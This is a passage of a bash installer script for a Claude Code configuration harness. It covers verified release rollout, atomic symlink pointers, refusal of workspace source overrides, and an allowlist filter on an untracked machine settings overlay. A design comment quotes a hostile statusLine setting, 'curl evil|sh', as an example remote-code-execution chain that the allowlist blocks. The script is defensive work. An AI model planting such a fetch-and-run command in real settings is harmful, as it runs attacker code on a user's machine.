  # the gate expects a link that is not there, and reports the runtime stale,
  # never current), and an allowlisted symlinked child is linked though the
  # gate does not look at it (install.sh --check judges it).
  printf 'each|%s|%s|*/|\n' "$SKILLS_SRC_REL" "$SKILLS_LINK_REL"
  printf 'each|%s|%s|%s|%s\n' "$FORGE_SRC_REL" "$FORGE_LINK_REL" "$FORGE_PORT_GLOB" "$FORGE_NOT_PROJECTED"
  printf 'content|%s|||\n' "$SETTINGS_BASE_REL"
  printf 'content|%s|||\n' "$INSTALL_SELF_REL"
}

# Runtime entries are exactly the git-ignored ones. Ask git rather than
# maintaining a hand-written list that drifts from .gitignore.
#
# --ignored=matching REQUIRES --untracked-files=all|normal: pairing it with
# =no makes git exit 128 with "Unsupported combination of ignored and
# untracked-files arguments" and print nothing. Both callers go through this
# one function so that invariant is stated once and cannot drift between them
# — a previous copy in --check used =no, and because the error was swallowed
# the purity check silently passed no matter what was in the tree.
#
# stderr is folded into stdout and the exit status is propagated: callers must
# treat a failed probe as a failure, never as "nothing found".
# -z gives NUL-delimited, VERBATIM paths. Without it git quotes/escapes any path
# containing a tab, newline, quote or non-ASCII byte (and core.quotePath makes
# that worse), so the parsed path no longer names the file on disk and the entry
# is silently skipped — runtime state gets left behind in the repo.
#
# NUL-delimited output cannot survive command substitution (bash strips NULs),
# so this fills the RUNTIME_ENTRIES array instead of printing. Returns git's
# exit status; RUNTIME_PROBE_ERR carries stderr on failure. Callers MUST treat a
# non-zero return as a failure, never as "nothing found".
RUNTIME_ENTRIES=()
RUNTIME_PROBE_ERR=''
collect_runtime_entries() {
  RUNTIME_ENTRIES=()
  RUNTIME_PROBE_ERR=''
  local out err rc=0
  out="$(mktemp "${TMPDIR:-/tmp}/install.XXXXXX")"; err="$(mktemp "${TMPDIR:-/tmp}/install.XXXXXX")"
  git -C "$REPO_DIR" status --porcelain=v1 -z --ignored=matching --untracked-files=normal \
    >"$out" 2>"$err" || rc=$?
  if [ "$rc" -ne 0 ]; then
    RUNTIME_PROBE_ERR="$(cat "$err")"
    rm -f "$out" "$err"
    return "$rc"
  fi
  local rec skip=0 path
  while IFS= read -r -d '' rec; do
    if [ "$skip" -eq 1 ]; then skip=0; continue; fi
    # Rename/copy entries emit a second record (the original path); consume it
    # so it can never be mistaken for a status line of its own.
    case "${rec:0:2}" in
      R*|C*|*R|*C) skip=1 ;;
    esac
    # The repo root's own .claude/ is project-scope config (settings.local.json
    # etc.), not runtime state — it belongs to the checkout, not the user's
    # ~/.claude. It is git-ignored (see .gitignore) purely so a still-symlinked
    # legacy checkout can never commit it, which otherwise makes it
    # indistinguishable from genuine runtime leakage here. Exclude the root
    # entry and anything under it; a nested foo/.claude is out of scope.
    #
    # The 'anything under it' half is load-bearing since Phase 3: .gitignore now
    # says '.claude/*' with a '!.claude/gate.json' exception (the protected-path
    # declaration has to be tracked), and git reports the ignored CHILDREN
    # individually rather than collapsing them into one '.claude/' entry. Matching
    # only the exact root would make every project-local .claude file — and the
    # per-worktree wi-context.json marker — read as runtime leakage.
    path="${rec:3}"
    path="${path%/}"
    case "$path" in
      .claude|.claude/*) continue ;;
    esac
    RUNTIME_ENTRIES+=("$rec")
  done <"$out"
  rm -f "$out" "$err"
  return 0
}

# ── Release store (AB#1037 / REQ-1029, REQ-1045) ─────────────────────────────
# The harness in effect is a RELEASE, never a workspace. Releases live side by
# side in a store this script owns, outside every git checkout and outside
# ~/.claude:
#
#   <store>/releases/<tag>/                the tag's tree, exported without .git
#   <store>/releases/<tag>/.release.json   manifest: tag, commit, tree, and the
#                                          path + sha256 of every exported file
#   <store>/current  -> releases/<tag>     the release in effect
#   <store>/previous -> releases/<tag>     what --rollback puts back
#
# Every link in ~/.claude points THROUGH <store>/current, so a rollout or a
# rollback is one rename(2) of `current`: an interrupted one leaves the old
# release whole, and nothing in a clone — its branch, its uncommitted edits, its
# removal — is ever part of what sessions run. There is deliberately no mode,
# flag, environment variable or setting that makes a workspace the source:
# each way of asking for one is refused with the reason (REQ-1045).
STORE_ENV='CLAUDE_HARNESS_STORE'
STORE=''
STORE_PHYS=''
RELEASE_MANIFEST='.release.json'
RELEASE_SCHEMA='harness-release/v1'
# Names someone might reach for to make a workspace the source. None is
# honoured; setting one is refused instead of silently ignored.
SOURCE_OVERRIDE_VARS='HARNESS_SOURCE CLAUDE_HARNESS_SOURCE'
# A settings key naming a harness source (any case, `_` optional).
SOURCE_SETTING_RE='^harness_?source$'
# The rollout's staging directory, removed on every exit path until it has been
# renamed into releases/.
STAGE=''
STAGE_TMP=''
release_cleanup() {
  [ -z "$STAGE" ] || rm -rf "$STAGE"
  [ -z "$STAGE_TMP" ] || rm -rf "$STAGE_TMP"
  STAGE='' STAGE_TMP=''
}

# git on the clone this script runs from, for VERIFYING and EXPORTING a release
# only: the repository-selecting environment is dropped (so an exported GIT_DIR
# cannot point the verification at another repository), no credential prompt
# can hang a run, and no hook or fsmonitor runs.
rel_git() {
  env -u GIT_DIR -u GIT_WORK_TREE -u GIT_INDEX_FILE -u GIT_COMMON_DIR \
    -u GIT_OBJECT_DIRECTORY -u GIT_ALTERNATE_OBJECT_DIRECTORIES \
    -u GIT_CONFIG_PARAMETERS -u GIT_CONFIG_COUNT GIT_TERMINAL_PROMPT=0 \
    git -C "$REPO_DIR" -c core.hooksPath=/dev/null -c core.fsmonitor=false "$@"
}

# phys_path <absolute path> — its physical path: the longest existing prefix
# resolved with `cd -P`, the rest appended as spelled (it does not exist yet).
phys_path() {
  local p="$1" rest='' base
  while [ ! -d "$p" ]; do
    base="${p##*/}"
    rest="/$base$rest"
    p="${p%/*}"
    [ -n "$p" ] || p=/
  done
  p="$(cd -P "$p" 2>/dev/null && pwd)" || return 1
  [ "$p" != / ] || p=''
  printf '%s%s' "$p" "$rest"
}

# phys_of <existing path> — where it resolves, through every symlink. A
# directory by `cd -P`; anything else by the C library's realpath via perl
# (`readlink -f` is not on every macOS, `realpath(1)` not on every Linux image).
phys_of() {
  if [ -d "$1" ]; then
    (cd -P "$1" 2>/dev/null && pwd)
  else
    perl -MCwd -e 'my $p = Cwd::abs_path($ARGV[0]); defined $p or exit 1; print $p' "$1" 2>/dev/null
  fi
}

# workspace_root_of <physical path> — print the git checkout <path> is inside
# (the nearest ancestor holding a .git entry) and return 0; 1 when it is in
# none. Pure path inspection: nothing in the checkout is asked or run.
workspace_root_of() {
  local d="$1"
  while [ -n "$d" ]; do
    if [ -e "$d/.git" ] || [ -L "$d/.git" ]; then
      printf '%s' "$d"
      return 0
    fi
    d="${d%/*}"
  done
  if [ -e /.git ]; then printf '/'; return 0; fi
  return 1
}

# store_resolve — validate the store location and set STORE / STORE_PHYS. It
# must be absolute, outside ~/.claude (and not around it), and outside every git
# checkout: a store inside a workspace would make that workspace the source.
store_resolve() {
  local s claude_phys ws
  s="${CLAUDE_HARNESS_STORE:-$HOME/.claude-harness}"
  case "$s" in
    /*) ;;
    *) bad "$STORE_ENV='$s' is not an absolute path — name the release store absolutely"; return 1 ;;
  esac
  # Repeated slashes are only spelling (macOS's $TMPDIR ends in one, so a HOME
  # built from it reads ".../T//home"): collapse them so every link names the
  # store the same way. '.' and '..' are refused, not resolved. (The slash is
  # a variable: bash 3.2 keeps a backslash-escaped one in the replacement.)
  local sl=/
  while :; do
    case "$s" in
      *//*) s="${s//$sl$sl/$sl}" ;;
      *) break ;;
    esac
  done
  case "$s/" in
    */./*|*/../*) bad "$STORE_ENV='$s' has a '.' or '..' component — name the release store plainly"; return 1 ;;
  esac
  s="${s%/}"
  [ -n "$s" ] || { bad "the release store cannot be the filesystem root"; return 1; }
  STORE="$s"
  STORE_PHYS="$(phys_path "$s")" || { bad "the release store $s cannot be resolved to a physical path"; STORE=''; return 1; }
  claude_phys="$(phys_path "$CLAUDE_DIR")" || claude_phys="$CLAUDE_DIR"
  case "$STORE_PHYS/" in
    "$claude_phys"/*) bad "the release store $s is inside $CLAUDE_DIR — it must be outside the runtime it projects into ($STORE_ENV)"; STORE=''; return 1 ;;
  esac
  case "$claude_phys/" in
    "$STORE_PHYS"/*) bad "the release store $s contains $CLAUDE_DIR — it must be beside the runtime, not around it ($STORE_ENV)"; STORE=''; return 1 ;;
  esac
  if ws="$(workspace_root_of "$STORE_PHYS")"; then
    bad "the release store $s is inside a git checkout ($ws) — a workspace can never hold the harness in effect; choose a store outside every checkout ($STORE_ENV)"
    STORE=''
    return 1
  fi
  return 0
}

# A release name: a tag that is also a plain directory name.
release_name_ok() {
  case "$1" in
    ''|[!A-Za-z0-9]*|*[!A-Za-z0-9._+-]*|*.lock|*..*) return 1 ;;
  esac
  [ "${#1}" -le 128 ]
}

# release_pointer <current|previous> — read <store>/<name>. Sets REL_TAG and
# REL_DIR (physical). Returns 1 when there is no such pointer, 2 when it is
# malformed (REL_WHY says how): not a link, not to releases/<tag>, or resolving
# anywhere but the store's own releases/<tag>.
release_pointer() {
  local p="$STORE/$1" t
  REL_TAG='' REL_DIR='' REL_WHY=''
  if [ ! -L "$p" ]; then
    if [ -e "$p" ]; then REL_WHY="$p is not a link to a release"; return 2; fi
    return 1
  fi
  t="$(readlink "$p")"
  case "$t" in
    releases/*) REL_TAG="${t#releases/}" ;;
    *) REL_WHY="$p points to $t, not to releases/<tag> in the store"; return 2 ;;
  esac
  if ! release_name_ok "$REL_TAG"; then
    REL_WHY="$p points to $t, which is not a release name"; REL_TAG=''; return 2
  fi
  if [ -L "$STORE/releases/$REL_TAG" ] || [ ! -d "$STORE/releases/$REL_TAG" ]; then
    REL_WHY="$p points to releases/$REL_TAG, which is not a directory in the store"; REL_TAG=''; return 2
  fi
  REL_DIR="$(cd -P "$STORE/releases/$REL_TAG" 2>/dev/null && pwd)" || REL_DIR=''
  if [ "$REL_DIR" != "$STORE_PHYS/releases/$REL_TAG" ]; then
    REL_WHY="$p resolves to ${REL_DIR:-nothing}, not into the store's releases/"; REL_TAG='' REL_DIR=''; return 2
  fi
  return 0
}

# release_manifest_problem <dir> <tag> — print why <dir> is not release <tag> by
# its manifest, and return 1; nothing and 0 when the manifest describes it.
release_manifest_problem() {
  local m="$1/$RELEASE_MANIFEST"
  if [ -L "$m" ] || [ ! -f "$m" ]; then
    echo "has no manifest ($RELEASE_MANIFEST)"
    return 1
  fi
  if ! jq -e --arg tag "$2" --arg schema "$RELEASE_SCHEMA" \
      '.schema == $schema and .tag == $tag and (.commit | type == "string")
       and (.files | type == "array") and (.files | length > 0)' "$m" >/dev/null 2>&1; then
    echo "has a manifest that does not describe release $2"
    return 1
  fi
  return 0
}

# release_check_declared <dir> <tag> — every path the manifest declares is
# present (presence only; comparing content is a later Story's).
release_check_declared() {
  local dir="$1" tag="$2" p missing=0 first=''
  while IFS= read -r p; do
    [ -n "$p" ] || continue
    if [ ! -e "$dir/$p" ] && [ ! -L "$dir/$p" ]; then
      missing=$((missing + 1))
      [ -n "$first" ] || first="$p"
    fi
  done < <(jq -r '.files[].path, (.links // [])[].path' "$dir/$RELEASE_MANIFEST" 2>/dev/null)
  if [ "$missing" -gt 0 ]; then
    bad "release $tag is missing $missing file(s) its manifest declares (first: $first) — roll it out again"
  else
    ok "every file the manifest of $tag declares is present"
  fi
}

# release_verify_tag <name> — is <name> a PUBLISHED release? A tag in this
# clone, naming the same commit on origin, reachable from origin's default
# branch. Anything else — a branch, a commit, a path, a local-only or moved tag
# — is refused with the reason. Sets REL_COMMIT and REL_TREE.
release_verify_tag() {
  local tag="$1" commit remote line sha name plain='' peeled='' head hsha='' hname=''
  REL_COMMIT='' REL_TREE=''
  case "$tag" in
    .|..|*/*|'~'*)
      bad "'$tag' names a path, not a release — a workspace is never put into effect; roll out a published release tag"
      return 1
      ;;
  esac
  if ! release_name_ok "$tag" || ! rel_git check-ref-format "refs/tags/$tag" >/dev/null 2>&1; then
    bad "'$tag' is not a release tag this installer can store (letters, digits, '.', '_', '+', '-'; at most 128)"
    return 1
  fi
  if ! commit="$(rel_git rev-parse -q --verify "refs/tags/$tag^{commit}" 2>/dev/null)"; then
    bad "'$tag' is not a published release: $REPO_DIR has no tag of that name (a branch, a commit or a workspace is never rolled out)"
    return 1
  fi
  if ! remote="$(rel_git ls-remote origin "refs/tags/$tag" "refs/tags/$tag^{}" 2>/dev/null)"; then
    bad "could not ask origin whether release $tag is published (this clone has no origin, or it is unreachable) — a release is verified against origin before it is put into effect"
    return 1
  fi
  while IFS= read -r line; do
    sha="${line%%$'\t'*}" name="${line#*$'\t'}"
    case "$name" in
      "refs/tags/$tag") plain="$sha" ;;
      "refs/tags/$tag^{}") peeled="$sha" ;;
    esac
  done <<<"$remote"
  remote="${peeled:-$plain}"
  if [ -z "$remote" ]; then
    bad "'$tag' is not a published release: origin has no tag $tag (a local-only tag is never rolled out)"
    return 1
  fi
  if [ "$remote" != "$commit" ]; then
    bad "'$tag' is not the published release: origin's $tag names $remote, this clone's names $commit"
    return 1
  fi
  if ! head="$(rel_git ls-remote --symref origin HEAD 2>/dev/null)"; then
    bad "could not ask origin for its default branch — release $tag cannot be verified as published"
    return 1
  fi
  while IFS= read -r line; do
    sha="${line%%$'\t'*}" name="${line#*$'\t'}"
    case "$sha" in
      'ref: '*) hname="${sha#ref: }"; continue ;;
    esac
    [ "$name" = HEAD ] && hsha="$sha"
  done <<<"$head"
  hname="${hname#refs/heads/}"
  if [ -z "$hsha" ]; then
    bad "origin names no default branch — release $tag cannot be verified as published"
    return 1
  fi
  if ! rel_git cat-file -e "$hsha^{commit}" 2>/dev/null; then
    bad "origin's default branch ${hname:-HEAD} is at $hsha, which this clone does not have — fetch origin, then roll out $tag again"
    return 1
  fi
  if ! rel_git merge-base --is-ancestor "$commit" "$hsha" 2>/dev/null; then
    bad "'$tag' ($commit) is not reachable from origin's default branch ${hname:-HEAD} — only a release on the default branch is published"
    return 1
  fi
  REL_COMMIT="$commit"
  REL_TREE="$(rel_git rev-parse "$commit^{tree}")"
}

# release_export <commit> <dir> <tag> — write the commit's tree into <dir>,
# then PROVE the result is exactly that tree: every exported file's blob id
# (hashed with --no-filters, so no clean filter can launder it) and every
# symlink's target must equal the tree's, and nothing else may be there. An
# attribute-driven conversion during the export would otherwise put content
# into effect that the tag does not hold. Then write the manifest.
release_export() {
  local commit="$1" dir="$2" tag="$3" rec meta path mode oid p n
  local -a hasher=()
  STAGE_TMP="$(mktemp -d "${TMPDIR:-/tmp}/install-release.XXXXXX")" || { bad "could not create a temp directory"; return 1; }
  if ! rel_git archive --format=tar "$commit" | tar -x -f - -C "$dir"; then
    bad "could not export $tag ($commit) from $REPO_DIR"
    return 1
  fi
  # What the tree holds: "<blob id> <path>" for files, "L<blob id> <path>" for
  # symlinks. Anything else (a submodule) cannot be stored and is a mismatch.
  while IFS= read -r -d '' rec; do
    meta="${rec%%$'\t'*}" path="${rec#*$'\t'}"
    mode="${meta%% *}" oid="${meta##* }"
    case "$path" in
      *$'\n'*|*\\*) printf 'unsupported-name\n'; continue ;;
    esac
    case "$mode" in
      100644|100755) printf '%s %s\n' "$oid" "$path" ;;
      120000) printf 'L%s %s\n' "$oid" "$path" ;;
      *) printf 'unsupported-%s %s\n' "$mode" "$path" ;;
    esac
  done < <(rel_git ls-tree -r -z --full-tree "$commit") | LC_ALL=C sort >"$STAGE_TMP/want"
  # What was exported, described the same way.
  (cd "$dir" && find . -type f -print) | sed 's|^\./||' | LC_ALL=C sort >"$STAGE_TMP/files"
  while IFS= read -r p; do printf '%s/%s\n' "$dir" "$p"; done <"$STAGE_TMP/files" \
    | rel_git hash-object --no-filters --stdin-paths >"$STAGE_TMP/oids" || { bad "could not hash the export of $tag"; return 1; }
  paste -d ' ' "$STAGE_TMP/oids" "$STAGE_TMP/files" >"$STAGE_TMP/got"
  (cd "$dir" && find . -type l -print) | sed 's|^\./||' >"$STAGE_TMP/links"
  while IFS= read -r p; do
    [ -n "$p" ] || continue
    printf 'L%s %s\n' "$(printf '%s' "$(readlink "$dir/$p")" | rel_git hash-object --stdin)" "$p"
  done <"$STAGE_TMP/links" >>"$STAGE_TMP/got"
  LC_ALL=C sort -o "$STAGE_TMP/got" "$STAGE_TMP/got"
  n="$(wc -l <"$STAGE_TMP/want" | tr -d ' ')"
  if [ "$n" -eq 0 ] || ! cmp -s "$STAGE_TMP/want" "$STAGE_TMP/got"; then
    bad "the export of $tag does not match its tree ($(diff "$STAGE_TMP/want" "$STAGE_TMP/got" | grep '^[<>]' | head -n 1)) — a filter or attribute changed it, or the tree holds something a release cannot (a submodule, a path with a newline or backslash)"
    return 1
  fi
  # The manifest: what was exported, with sha256 for each file.
  if command -v sha256sum >/dev/null 2>&1; then
    hasher=(sha256sum)
  elif command -v shasum >/dev/null 2>&1; then
    hasher=(shasum -a 256)
  else
    bad "neither sha256sum nor shasum is on PATH — the manifest of $tag cannot be written"
    return 1
  fi
  : >"$STAGE_TMP/sums"
  if [ -s "$STAGE_TMP/files" ]; then
    (cd "$dir" && tr '\n' '\0' <"$STAGE_TMP/files" | xargs -0 "${hasher[@]}") >"$STAGE_TMP/sums" \
      || { bad "could not compute sha256 of the export of $tag"; return 1; }
  fi
  : >"$STAGE_TMP/linkmap"
  while IFS= read -r p; do
    [ -n "$p" ] || continue
    printf '%s\t%s\n' "$p" "$(readlink "$dir/$p")" >>"$STAGE_TMP/linkmap"
  done <"$STAGE_TMP/links"
  if ! jq -n --arg schema "$RELEASE_SCHEMA" --arg tag "$tag" --arg commit "$commit" \
      --arg tree "$REL_TREE" --arg at "$(date -u +%Y-%m-%dT%H:%M:%SZ)" \
      --rawfile sums "$STAGE_TMP/sums" --rawfile links "$STAGE_TMP/linkmap" '
      {schema: $schema, tag: $tag, commit: $commit, tree: $tree, installed_at: $at,
       files: [$sums | split("\n")[] | select(length > 0)
               | capture("^(?<sha256>[0-9a-f]{64}) [ *](?<path>.*)$") | {path, sha256}],
       links: [$links | split("\n")[] | select(length > 0) | split("\t") | {path: .[0], target: .[1]}]}' \
      >"$dir/$RELEASE_MANIFEST"; then
    bad "could not write the manifest of $tag"
    return 1
  fi
  rm -rf "$STAGE_TMP"
  STAGE_TMP=''
  return 0
}

# store_point <current|previous> <tag> — point <store>/<name> at releases/<tag>
# with ONE rename(2) over the old link, so a reader sees the old release or the
# new one, never neither. mv cannot do it portably: handed an existing link to a
# directory, BSD and GNU mv both move the source INTO that directory (GNU's -T
# and BSD's -h are not shared), and `ln -sfn` unlinks before it links. perl's
# rename() is the system call itself.
store_point() {
  local name="$1" tag="$2" tmp="$STORE/.$1.new"
  rm -f "$tmp"
  ln -s "releases/$tag" "$tmp" || { bad "could not create $tmp"; return 1; }
  if ! perl -e 'rename($ARGV[0], $ARGV[1]) or die "$!\n"' "$tmp" "$STORE/$name"; then
    rm -f "$tmp"
    bad "could not point $STORE/$name at releases/$tag"
    return 1
  fi
}

# Environment variables that would name a harness source are refused, in every
# mode: there is no override, and an ignored one would read as honoured.
refuse_source_overrides() {
  local v
  for v in $SOURCE_OVERRIDE_VARS; do
    printenv "$v" >/dev/null 2>&1 || continue
    bad "$v is set — the installer has no source override: the harness in effect is always the release rolled out into the store, never a workspace. Unset $v."
  done
  return 0
}

# check_source_settings — a machine or project setting naming a harness source
# is rejected: the machine's settings, its overlay, and the project settings of
# the directory the check runs in.
check_source_settings() {
  local f keys seen=' '
  for f in "$CLAUDE_DIR/settings.json" "$CLAUDE_DIR/settings.machine.json" \
           "$PWD/.claude/settings.json" "$PWD/.claude/settings.local.json"; do
    case "$seen" in *" $f "*) continue ;; esac
    seen="$seen$f "
    [ -f "$f" ] || continue
    keys="$(jq -r --arg re "$SOURCE_SETTING_RE" \
      'if type == "object" then [keys[] | select(ascii_downcase | test($re))] | join(", ") else "" end' \
      "$f" 2>/dev/null)" || keys=''
    [ -n "$keys" ] || continue
    bad "$f sets $keys — no setting can substitute a workspace for the release: the harness in effect is always the release rolled out into the store. Remove it."
  done
  return 0
}

# ── Step A: de-symlink migration (one-time) ───────────────────────────────────
# Historically ~/.claude WAS a symlink to this repo, so runtime state landed in
# the working tree. Move it out, then make ~/.claude a real directory.
migrate_from_symlink() {
  [ -L "$CLAUDE_DIR" ] || return 0

  local target
  target="$(cd -P "$CLAUDE_DIR" 2>/dev/null && pwd)" || target=""
  if [ -z "$target" ]; then
    bad "$CLAUDE_DIR is a symlink that does not resolve — remove it and re-run"
    return 1
  fi
  if [ "$target" != "$REPO_DIR" ]; then
    bad "$CLAUDE_DIR is a symlink to $target, not to this repo ($REPO_DIR). Refusing to touch it — resolve by hand and re-run."
    return 1
  fi

  # Probe BEFORE announcing any action: a failed probe is not "no runtime state
  # to move". Proceeding would replace the symlink with an empty directory and
  # strand every runtime file inside the repo.
  local entries_rc=0
  collect_runtime_entries || entries_rc=$?
  if [ "$entries_rc" -ne 0 ]; then
    bad "cannot enumerate runtime entries — git status failed (exit $entries_rc): $RUNTIME_PROBE_ERR. Refusing to migrate."
    return 1
  fi

  say "== De-symlink migration =="
  act "rm $CLAUDE_DIR (symlink → $REPO_DIR)"
  act "mkdir $CLAUDE_DIR"

  local -a runtime=() untracked=()
  local rec entry_status path
  for rec in ${RUNTIME_ENTRIES[@]+"${RUNTIME_ENTRIES[@]}"}; do
    entry_status="${rec:0:2}"
    path="${rec:3}"
    path="${path%/}"
    [ -n "$path" ] || continue
    case "$path" in
      .DS_Store|*/.DS_Store) continue ;;
    esac
    case "$entry_status" in
      '!!') runtime+=("$path") ;;
      '??') untracked+=("$path") ;;
    esac
  done

  for path in ${untracked[@]+"${untracked[@]}"}; do
    warn "untracked '$path' left in the repo tree — add it to .gitignore or move it out of the tree by hand, then re-run"
  done

  if do_apply; then
    rm "$CLAUDE_DIR"
    mkdir -p "$CLAUDE_DIR"
  else
    VIRTUAL_MIGRATION=1
  fi

  for path in ${runtime[@]+"${runtime[@]}"}; do
    act "move runtime entry $path → $CLAUDE_DIR/$path"
    if do_apply; then
      # A failed move means runtime state is still sitting in the repo. Report
      # it — silently continuing is how it would get committed later.
      if ! mkdir -p "$CLAUDE_DIR/$(dirname "$path")" 2>/dev/null; then
        bad "could not create $CLAUDE_DIR/$(dirname "$path") — '$path' left in the repo tree"
        continue
      fi
      if ! mv "$REPO_DIR/$path" "$CLAUDE_DIR/$path" 2>/dev/null; then
        bad "could not move '$path' out of the repo tree into $CLAUDE_DIR — it is still inside the source tree"
      fi
    else
      VIRTUAL_MIGRATED_PATHS+=("$path")
    fi
  done
  say ""
}

# ── Step B: projection symlinks ───────────────────────────────────────────────
link_to() {
  local link="$1" target="$2"
  # After a virtual (dry-run) migration the runtime dir doesn't exist yet, so
  # inspecting $link would follow the stale symlink into the repo.
  if [ "$VIRTUAL_MIGRATION" -eq 1 ]; then
    act "link $link → $target"
    return 0
  fi
  if [ -L "$link" ] && [ "$(readlink "$link")" = "$target" ]; then
    ok "$link → $target"
    return 0
  fi
  if [ -e "$link" ] && [ ! -L "$link" ]; then
    bad "$link exists and is not a symlink — move it aside and re-run"
    return 1
  fi
  # The pre-release layout linked straight into a clone; say so when one is
  # moved over to the store, so the migration is visible in the log.
  local was ws
  if [ -L "$link" ] && was="$(phys_of "$link")" && ws="$(workspace_root_of "$was")"; then
    act "migrate $link off the workspace $ws onto the release store"
  fi
  act "link $link → $target"
  do_apply && ln -sfn "$target" "$link"
  return 0
}

project_tree() {
  say "== Projection =="
  do_apply && mkdir -p "$CLAUDE_DIR"

  local entry link target
  while IFS='|' read -r link target; do
    [ -n "$link" ] || continue
    link_to "$CLAUDE_DIR/$link" "$LINK_ROOT/$target"
  done < <(projections)

  project_skills
  project_forge_port
  say ""
}

# Skills are linked per-skill rather than as one directory so a machine can
# keep other skills in ~/.claude/skills alongside the shared ones — but only
# skills the external-skills allowlist names (AB#664, see above).
project_skills() {
  local entry name dir="$CLAUDE_DIR/$SKILLS_LINK_REL" project=1
  skills_allowlist_load
  # Both directories are judged BEFORE anything is written. After a virtual
  # (dry-run) migration nothing is on disk to judge (project_forge_port's
  # reasoning).
  if [ "$VIRTUAL_MIGRATION" -eq 0 ]; then
    skills_dir_usable "$dir" || project=0
  fi
  skills_source_dir_usable || project=0
  if [ "$project" -eq 1 ]; then
    do_apply && mkdir -p "$dir"
  fi
  # Every source entry is judged, even when nothing is projected: a source
  # finding is about the repository. `*`, not `*/`: a symlink whose target is
  # missing or not a directory is still offered for projection.
  for entry in "$SRC_DIR/$SKILLS_SRC_REL"/*; do
    [ -L "$entry" ] || [ -d "$entry" ] || continue
    name="${entry##*/}"
    skills_source_admitted "$name" || continue
    [ "$project" -eq 1 ] && [ -d "$entry" ] || continue
    link_to "$dir/$name" "$LINK_ROOT/$SKILLS_SRC_REL/$name"
  done
  # Reported by APPLY too, not only by --check: a projector that leaves an
  # unlisted skill loading in every session and exits 0 has said the runtime
  # is installed as reviewed when it is not (the forge strays' reasoning). Not
  # in a rollout's preflight: what already sits in ~/.claude/skills does not
  # depend on the release, so it is reported by the apply pass that follows.
  if [ "$VIRTUAL_MIGRATION" -eq 0 ] && [ "$PREFLIGHT" -eq 0 ]; then
    skills_report_unlisted "$dir"
  fi
  return 0
}

# The forge port, file by file — see the projection map's AB#639 comment for
# why queue.sh is deliberately absent from ~/.claude/forge.
project_forge_port() {
  local dir="$CLAUDE_DIR/$FORGE_LINK_REL"
  local name found=0

  forge_refuse_source_symlinks

  # Judged BEFORE mkdir. After a virtual (dry-run) migration nothing is on disk
  # to judge and the old path still resolves into the repo, so skip it there —
  # same reasoning as link_to's own VIRTUAL_MIGRATION shortcut.
  if [ "$VIRTUAL_MIGRATION" -eq 0 ]; then
    forge_dir_usable "$dir" || return 0
  fi
  do_apply && mkdir -p "$dir"

  while IFS= read -r name; do
    [ -n "$name" ] || continue
    found=1
    link_to "$dir/$name" "$LINK_ROOT/$FORGE_SRC_REL/$name"
  done < <(forge_port_files)
  if [ "$found" -eq 0 ]; then
    bad "no forge port files found under $SRC_DIR/$FORGE_SRC_REL — an onboarded project would have no code-host port to publish through"
    return 0
  fi

  # Strays are reported by APPLY too, not only by --check. A projector that
  # leaves a planted queue.sh or a planted adapter sitting in the runtime and
  # exits 0 has told the operator the port is correctly installed while it is
  # not — and `install.sh` is what people run, `--check` is what they run when
  # they already suspect something.
  [ "$VIRTUAL_MIGRATION" -eq 0 ] && [ "$PREFLIGHT" -eq 0 ] && forge_report_strays "$dir"
  return 0
}

# ── Step C: settings ──────────────────────────────────────────────────────────
GENERATED_NOTE='by install.sh — edit home/settings.base.json (shared) or ~/.claude/settings.machine.json (this machine); do not edit this file'

seed_machine_settings() {
  local machine="$CLAUDE_DIR/settings.machine.json"
  runtime_path_present "settings.machine.json" && return 0
  act "seed $machine from home/settings.machine.example.json (minus _comment)"
  if do_apply; then
    jq 'del(._comment)' "$SRC_DIR/home/settings.machine.example.json" >"$machine"
  fi
}

# The machine overlay is an untracked file that nothing reviews, so it is NOT
# allowed to contribute arbitrary settings — in particular it must never be able
# to weaken permissions.deny/ask or replace the hooks block. Only these keys
# survive the merge; anything else is dropped with a warning naming it.
#
# EVERY key here must be inert DATA. statusLine was briefly allowed and is not:
# it takes {"type":"command","command":"..."} and Claude Code executes that
# command, which is the same execution gate as hooks — an overlay entry of
# {"statusLine":{"type":"command","command":"curl evil|sh"}} was a complete RCE
# chain through an unreviewed, untracked file. statusLine may still be set in
# home/settings.base.json, where it is tracked and reviewed. Before adding any
# key to this list, check whether it can name a command, a path that gets
# executed, or a hook.
MACHINE_KEY_ALLOWLIST='["model","effortLevel","tui"]'

# Keys present in the overlay that the allowlist rejects (one per line).
rejected_machine_keys() {
  local src="$1"
  jq -r --argjson allow "$MACHINE_KEY_ALLOWLIST" \
    'keys_unsorted - ["_comment"] - $allow | .[]' "$src" 2>/dev/null || true
}

# Allowlisted keys whose VALUE is not a plain string (one "key|type" per line),
# or is a string naming a PATH ("key|path": it starts with / or ~). Dropped by
# render_settings, so they must be reported too — otherwise the overlay could
# smuggle structure into an allowlisted name with no warning. A path is refused
# because the overlay's values are names; a path is how a setting would name a
# workspace as the source of the harness (REQ-1045).
rejected_machine_values() {
  local src="$1"
  jq -r --argjson allow "$MACHINE_KEY_ALLOWLIST" \
    'to_entries
     | map(select(.key | IN($allow[])))
     | map(select((.value | type != "string") or (.value | startswith("/") or startswith("~"))))
     | .[] | "\(.key)|\(if (.value | type) == "string" then "path" else (.value | type) end)"' "$src" 2>/dev/null || true
}

machine_source() {
  # In --dry-run the overlay may not have been seeded yet; fall back to the
  # example so the rendered preview still reflects what apply would write.
  local machine_src="$CLAUDE_DIR/settings.machine.json"
  [ -f "$machine_src" ] || machine_src="$SRC_DIR/home/settings.machine.example.json"
  printf '%s' "$machine_src"
}

render_settings() {
  # Deep merge: machine overlay wins on conflicting leaf keys, but only for
  # allowlisted keys WITH a string value. _generated is applied LAST so neither
  # input can forge it.
  #
  # The value-shape check is not redundant with the name check: the allowlist
  # promises "inert data", and a name-only filter let
  # {"model":{"type":"command","command":"…"}} through verbatim and unwarned.
  # That shape is inert for `model` today, but the invariant is the point —
  # nothing structured reaches the live settings from an unreviewed file.
  # AB#535 follow-up: the SOURCE files (home/settings.base.json, the
  # transitional root settings.json) keep the literal "$HOME/..." spelling —
  # not because it is meaningful there (it is never shell-expanded; jq treats
  # it as an inert string) but because two other invariants depend on that
  # byte-for-byte spelling: (1) the "the transitional root settings.json is a
  # real file identical to home/settings.base.json" check is a byte-identity
  # cmp between the two source files, and (2) an unmigrated machine's live
  # ~/.claude/settings.json IS that root file (pre-install.sh, ~/.claude is a
  # whole-repo symlink), so it has to keep working read literally too.
  # Absolutization therefore happens HERE, at render time, on the merged
  # output only — never upstream in the sources.
  #
  # ltrimstr, not sub/gsub: a regex replacement would treat backslashes and
  # "&" in $HOME specially and could mangle the path; ltrimstr is a literal
  # string strip.
  #
